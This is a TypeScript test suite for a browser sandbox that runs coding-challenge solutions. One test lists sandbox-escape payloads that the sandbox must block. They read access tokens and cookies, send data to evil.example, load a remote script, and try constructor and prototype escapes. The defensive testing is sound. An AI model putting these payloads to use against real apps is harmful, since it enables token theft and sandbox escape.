import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { CODING_PROBLEMS } from '../src/data/codingChallenges.ts';
import { runJsInSandbox, deepEqual, safeFormatValue } from '../src/lib/jsInterpreter.ts';
import { runJsChallengeTests } from '../src/lib/jsSandboxRunner.ts';

describe('Coding Arena isolated JS interpreter', () => {
  it('passes starter solutions for every executable JS challenge in codingChallenges.ts', () => {
    const executable = CODING_PROBLEMS.filter(
      (p) => p.functionName && Array.isArray(p.testCases) && p.testCases.length > 0
    );
    assert.ok(executable.length >= 18, `Expected >= 18 executable challenges, found ${executable.length}`);

    for (const problem of executable) {
      const result = runJsInSandbox(
        problem.starterCode.javascript,
        problem.functionName!,
        problem.testCases!
      );
      assert.equal(
        result.ok,
        true,
        `Challenge "${problem.id}" failed to run: ${result.errorType} - ${result.error}`
      );
      assert.equal(
        result.passedCount,
        result.totalCount,
        `Challenge "${problem.id}" failed test cases: ${JSON.stringify(result.results)}`
      );
      assert.ok(result.durationMs >= 0);
    }
  });

  it('supports arrow functions, closures, destructuring, default/rest params, optional chaining, Set, switch, try/catch, and console.log', () => {
    const code = `
      const helper = (x, y = 2, ...rest) => {
        const total = rest.reduce((acc, n) => acc + n, x + y);
        return total;
      };
      function solve(input) {
        console.log('input length', input?.length ?? 0);
        const uniq = new Set(input);
        let label;
        switch (uniq.size) {
          case 0: label = 'empty'; break;
          case 1: label = 'single'; break;
          default: label = 'multi';
        }
        let caught = false;
        try {
          throw new Error('expected');
        } catch (err) {
          caught = err instanceof Error && err.message === 'expected';
        }
        return { sum: helper(1, undefined, 3, 4), size: uniq.size, label, caught };
      }
    `;
    const result = runJsInSandbox(code, 'solve', [
      { args: [[1, 2, 2, 3]], expected: { caught: true, label: 'multi', size: 3, sum: 10 } },
    ]);
    assert.equal(result.ok, true, result.error);
    assert.equal(result.passedCount, 1);
    assert.deepEqual(result.logs, ['input length 4']);
  });

  it('reports incorrect solutions cleanly without crashing', () => {
    const code = `function maxSubArray(nums) { return 0; }`;
    const result = runJsInSandbox(code, 'maxSubArray', [
      { args: [[-2, 1, -3, 4, -1, 2, 1, -5, 4]], expected: 6 },
      { args: [[0]], expected: 0 },
    ]);
    assert.equal(result.ok, true);
    assert.equal(result.passedCount, 1);
    assert.equal(result.totalCount, 2);
    assert.equal(result.results[0].passed, false);
    assert.equal(result.results[0].expected, '6');
    assert.equal(result.results[0].actual, '0');
    assert.equal(result.results[1].passed, true);
  });

  it('reports missing function or non-function bindings', () => {
    const missing = runJsInSandbox('function other() { return 1; }', 'maxSubArray', [
      { args: [[1]], expected: 1 },
    ]);
    assert.equal(missing.ok, false);
    assert.equal(missing.errorType, 'missing_function');

    const notFn = runJsInSandbox('const maxSubArray = 42;', 'maxSubArray', [
      { args: [[1]], expected: 1 },
    ]);
    assert.equal(notFn.ok, false);
    assert.equal(notFn.errorType, 'missing_function');
  });

  it('reports syntax errors with SyntaxError category', () => {
    const result = runJsInSandbox('function maxSubArray(nums) { return nums[0];', 'maxSubArray', [
      { args: [[1]], expected: 1 },
    ]);
    assert.equal(result.ok, false);
    assert.equal(result.errorType, 'syntax');
    assert.match(result.error || '', /SyntaxError/);
  });

  it('reports runtime errors and guards against oversized allocations', () => {
    const refErr = runJsInSandbox('function f() { return doesNotExist + 1; }', 'f', [
      { args: [], expected: 1 },
    ]);
    assert.equal(refErr.ok, true);
    assert.equal(refErr.results[0].passed, false);
    assert.equal(refErr.results[0].errorType, 'runtime');
    assert.match(refErr.results[0].error || '', /ReferenceError/);

    const oom = runJsInSandbox('function f() { return new Array(1000000000); }', 'f', [
      { args: [], expected: [] },
    ]);
    assert.equal(oom.ok, true);
    assert.equal(oom.results[0].passed, false);
    assert.equal(oom.results[0].errorType, 'runtime');
    assert.match(oom.results[0].error || '', /limit|length/i);
  });

  it('stops infinite loops and infinite recursion promptly', () => {
    const whileLoop = runJsInSandbox('function f() { while (true) {} }', 'f', [
      { args: [], expected: 0 },
    ], { maxSteps: 5_000, maxExecutionMs: 500 });
    assert.equal(whileLoop.ok, false);
    assert.equal(whileLoop.errorType, 'timeout');

    const forLoop = runJsInSandbox('function f() { for (;;) {} }', 'f', [
      { args: [], expected: 0 },
    ], { maxSteps: 5_000, maxExecutionMs: 500 });
    assert.equal(forLoop.ok, false);
    assert.equal(forLoop.errorType, 'timeout');

    const tryCatchLoop = runJsInSandbox(
      'function f() { try { while (true) {} } catch (e) { return 0; } }',
      'f',
      [{ args: [], expected: 0 }],
      { maxSteps: 5_000, maxExecutionMs: 500 }
    );
    assert.equal(tryCatchLoop.ok, false);
    assert.equal(tryCatchLoop.errorType, 'timeout');

    const recursion = runJsInSandbox('function f(n) { return f(n + 1); }', 'f', [
      { args: [0], expected: 0 },
    ], { maxCallDepth: 64 });
    assert.equal(recursion.ok, true);
    assert.equal(recursion.results[0].passed, false);
    assert.equal(recursion.results[0].errorType, 'runtime');
    assert.match(recursion.results[0].error || '', /Maximum call stack size exceeded/);
  });

  it('blocks access to sensitive app storage, DOM, parent frames, network APIs, and eval/prototype escapes', () => {
    const payloads = [
      `function f() { return localStorage.getItem('cp_access_token'); }`,
      `function f() { return sessionStorage.getItem('token'); }`,
      `function f() { return document.cookie; }`,
      `function f() { return window.parent.location.href; }`,
      `function f() { return window.localStorage; }`,
      `function f() { return globalThis; }`,
      `function f() { return self.postMessage('hi'); }`,
      `function f() { return fetch('https://evil.example/steal'); }`,
      `function f() { return new XMLHttpRequest(); }`,
      `function f() { return new WebSocket('wss://evil.example'); }`,
      `function f() { return new EventSource('https://evil.example'); }`,
      `function f() { return navigator.sendBeacon('https://evil.example', 'x'); }`,
      `function f() { return importScripts('https://evil.example/pwn.js'); }`,
      `function f() { return eval('1 + 1'); }`,
      `function f() { return new Function('return 1')(); }`,
      `function f() { return ({}).constructor.constructor('return this')(); }`,
      `function f() { const k = 'const' + 'ructor'; return ({})[k]; }`,
      `function f() { return ({}).__proto__; }`,
      `function f() { const o = { ['__proto__']: { hacked: true } }; return o; }`,
      `function f() { try { localStorage.getItem('cp_access_token'); } catch (e) { return 42; } }`,
      `function f() { return process.env; }`,
      `function f() { return require('fs'); }`,
      `function f() { return typeof window; }`,
    ];

    for (const code of payloads) {
      const result = runJsInSandbox(code, 'f', [{ args: [], expected: 42 }]);
      assert.equal(
        result.ok,
        false,
        `Payload was NOT blocked: ${code} -> ${JSON.stringify(result)}`
      );
      assert.equal(
        result.errorType,
        'security',
        `Expected security error for ${code}, got ${result.errorType}: ${result.error}`
      );
    }
  });

  it('allows local variables shadowing names like top or parent without false positives', () => {
    const code = `
      function stackTop(nums) {
        const top = nums[nums.length - 1];
        const parent = nums[0];
        return top + parent;
      }
    `;
    const result = runJsInSandbox(code, 'stackTop', [{ args: [[2, 5, 8]], expected: 10 }]);
    assert.equal(result.ok, true, result.error);
    assert.equal(result.passedCount, 1);
  });

  it('does not mutate caller test case inputs and handles edge-case equality/formatting', () => {
    const input = [3, 1, 2];
    const result = runJsInSandbox(
      'function sortInPlace(a) { return a.sort((x, y) => x - y); }',
      'sortInPlace',
      [{ args: [input], expected: [1, 2, 3] }]
    );
    assert.equal(result.ok, true);
    assert.equal(result.passedCount, 1);
    assert.deepEqual(input, [3, 1, 2]);

    assert.equal(deepEqual({ a: 1, b: [2, 3] }, { b: [2, 3], a: 1 }), true);
    assert.equal(deepEqual(NaN, NaN), true);
    assert.equal(deepEqual(-0, 0), true);

    const cyclic: Record<string, unknown> = { a: 1 };
    cyclic.self = cyclic;
    assert.match(safeFormatValue(cyclic), /Circular/);
  });

  it('fails closed when Web Worker is unavailable and terminates hanging workers on timeout/abort', async () => {
    const origWorker = (globalThis as { Worker?: unknown }).Worker;
    try {
      delete (globalThis as { Worker?: unknown }).Worker;
      const noWorker = await runJsChallengeTests('function f() { return 1; }', 'f', [
        { args: [], expected: 1 },
      ]);
      assert.equal(noWorker.ok, false);
      assert.equal(noWorker.errorType, 'security');

      let terminated = 0;
      class HangingWorker {
        onmessage: ((e: MessageEvent) => void) | null = null;
        onerror: ((e: ErrorEvent) => void) | null = null;
        postMessage() {
          // Never responds to simulate infinite loop blocking worker thread
        }
        terminate() {
          terminated += 1;
        }
      }
      (globalThis as { Worker?: unknown }).Worker = HangingWorker;

      const timedOut = await runJsChallengeTests('function f() { while(true){} }', 'f', [
        { args: [], expected: 1 },
      ], { timeoutMs: 120 });
      assert.equal(timedOut.ok, false);
      assert.equal(timedOut.errorType, 'timeout');
      assert.equal(terminated, 1);

      const controller = new AbortController();
      const promise = runJsChallengeTests('function f() { while(true){} }', 'f', [
        { args: [], expected: 1 },
      ], { timeoutMs: 5_000, signal: controller.signal });
      controller.abort();
      const cancelled = await promise;
      assert.equal(cancelled.ok, false);
      assert.equal(cancelled.errorType, 'timeout');
      assert.equal(terminated, 2);
    } finally {
      if (origWorker === undefined) {
        delete (globalThis as { Worker?: unknown }).Worker;
      } else {
        (globalThis as { Worker?: unknown }).Worker = origWorker;
      }
    }
  });

  it('keeps zero eval()/new Function() in src/ and preserves restrictive CSP without unsafe-eval', () => {
    const rootDir = path.resolve(import.meta.dirname, '..');
    const srcDir = path.join(rootDir, 'src');
    const files: string[] = [];
    const walk = (dir: string) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) walk(full);
        else if (/\.(ts|tsx|js|jsx)$/.test(entry.name)) files.push(full);
      }
    };
    walk(srcDir);

    const dangerous = /\bnew\s+Function\s*\(|\beval\s*\(/;
    for (const file of files) {
      const content = fs.readFileSync(file, 'utf8');
      assert.equal(
        dangerous.test(content),
        false,
        `Found forbidden eval()/new Function() in ${path.relative(rootDir, file)}`
      );
    }

    const headersPath = path.join(rootDir, 'public', '_headers');
    const headersContent = fs.readFileSync(headersPath, 'utf8');
    assert.equal(headersContent.includes('unsafe-eval'), false, 'CSP must not contain unsafe-eval');
    assert.equal(headersContent.includes("script-src 'self'"), true);
    assert.equal(headersContent.includes('worker-src'), true);
  });

  it('handles optional chaining short-circuits, per-iteration for-let closures, toSorted, and DoS/built-in guards', () => {
    const chain = runJsInSandbox(
      'function f(x) { return [x?.a.b(), x?.a?.b.c]; }',
      'f',
      [{ args: [null], expected: [undefined, undefined] }]
    );
    assert.equal(chain.ok, true, chain.error);
    assert.equal(chain.passedCount, 1);

    const closures = runJsInSandbox(
      'function f() { const fns = []; for (let i = 0; i < 3; i++) { fns.push(() => i); } return fns.map(fn => fn()); }',
      'f',
      [{ args: [], expected: [0, 1, 2] }]
    );
    assert.equal(closures.ok, true, closures.error);
    assert.equal(closures.passedCount, 1);

    const constLoop = runJsInSandbox(
      'function f() { for (const i = 0; i < 1; ) { i = 2; } return 0; }',
      'f',
      [{ args: [], expected: 0 }]
    );
    assert.equal(constLoop.ok, true);
    assert.equal(constLoop.results[0].passed, false);
    assert.equal(constLoop.results[0].errorType, 'runtime');
    assert.match(constLoop.results[0].error || '', /constant variable/);

    const arrayFromDos = runJsInSandbox(
      'function f() { return Array.from({ length: 1000000000 }); }',
      'f',
      [{ args: [], expected: [] }]
    );
    assert.equal(arrayFromDos.ok, true);
    assert.equal(arrayFromDos.results[0].passed, false);
    assert.match(arrayFromDos.results[0].error || '', /limit/i);

    const repeatDos = runJsInSandbox(
      'function f() { return "a".repeat(10000000); }',
      'f',
      [{ args: [], expected: '' }]
    );
    assert.equal(repeatDos.ok, true);
    assert.equal(repeatDos.results[0].passed, false);
    assert.match(repeatDos.results[0].error || '', /limit/i);

    const delBuiltin = runJsInSandbox(
      'function f() { delete Math.max; return 1; }',
      'f',
      [{ args: [], expected: 1 }]
    );
    assert.equal(delBuiltin.ok, false);
    assert.equal(delBuiltin.errorType, 'security');

    const frozenDelete = runJsInSandbox(
      'function f() { const o = Object.freeze({ a: 1 }); delete o.a; return o.a; }',
      'f',
      [{ args: [], expected: 1 }]
    );
    assert.equal(frozenDelete.ok, true, frozenDelete.error);
    assert.equal(frozenDelete.passedCount, 1);

    const toSorted = runJsInSandbox(
      'function f(nums) { return typeof nums.toSorted === "function" ? nums.toSorted((a, b) => b - a) : [...nums].sort((a, b) => b - a); }',
      'f',
      [{ args: [[1, 3, 2]], expected: [3, 2, 1] }]
    );
    assert.equal(toSorted.ok, true, toSorted.error);
    assert.equal(toSorted.passedCount, 1);
  });

  it('rejects malformed worker response items', async () => {
    const origWorker = (globalThis as { Worker?: unknown }).Worker;
    try {
      class CorruptWorker {
        onmessage: ((e: MessageEvent) => void) | null = null;
        onerror: ((e: ErrorEvent) => void) | null = null;
        postMessage(req: { requestId: string }) {
          queueMicrotask(() => {
            this.onmessage?.({
              data: {
                requestId: req.requestId,
                result: {
                  ok: true,
                  durationMs: 1,
                  passedCount: 1,
                  totalCount: 1,
                  results: [{ bad: 'shape' }],
                  logs: [],
                },
              },
            } as MessageEvent);
          });
        }
        terminate() {}
      }
      (globalThis as { Worker?: unknown }).Worker = CorruptWorker;
      const res = await runJsChallengeTests('function f() { return 1; }', 'f', [
        { args: [], expected: 1 },
      ]);
      assert.equal(res.ok, false);
      assert.equal(res.errorType, 'runtime');
      assert.match(res.error || '', /invalid response/i);
    } finally {
      if (origWorker === undefined) {
        delete (globalThis as { Worker?: unknown }).Worker;
      } else {
        (globalThis as { Worker?: unknown }).Worker = origWorker;
      }
    }
  });
});
